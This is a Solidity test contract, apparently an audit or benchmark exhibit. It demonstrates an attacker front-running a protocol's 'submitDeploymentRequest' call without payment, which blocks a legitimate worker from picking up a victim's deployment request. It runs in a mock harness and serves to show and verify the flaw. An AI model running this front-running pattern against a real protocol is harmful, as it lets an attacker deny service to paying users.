// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_397_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupTopUp(victim);

        bytes32 pid1 = keccak256("p1");
        bytes32 rid1 = _createReq(victim, pid1);
        _runProbe(pid1, rid1, address(0x1111), true);

        bytes32 pid2 = keccak256("p2");
        bytes32 rid2 = _createReq(victim, pid2);

        // Attacker front-runs with zero msg.value and no payment/escrow check
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, rid2);

        _runProbe(pid2, rid2, address(0x2222), false);
    }

    function _setupTopUp(address victim) private {
        blueprint.addPaymentAddress(address(mockToken));
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), 100e18);
    }

    function _createReq(address user, bytes32 pid) private returns (bytes32 rid) {
        vm.prank(user);
        rid = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server");
    }

    function _runProbe(bytes32 pid, bytes32 rid, address worker, bool expectOk) private {
        bytes memory data =
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, rid);
        vm.prank(worker);
        (bool ok, ) = _probe("submitDeploymentRequest", address(blueprint), data);
        if (expectOk) {
            assertTrue(ok, "legit pickup failed before attack");
        } else {
            assertFalse(ok, "legit pickup should be blocked after attack");
        }
    }
}
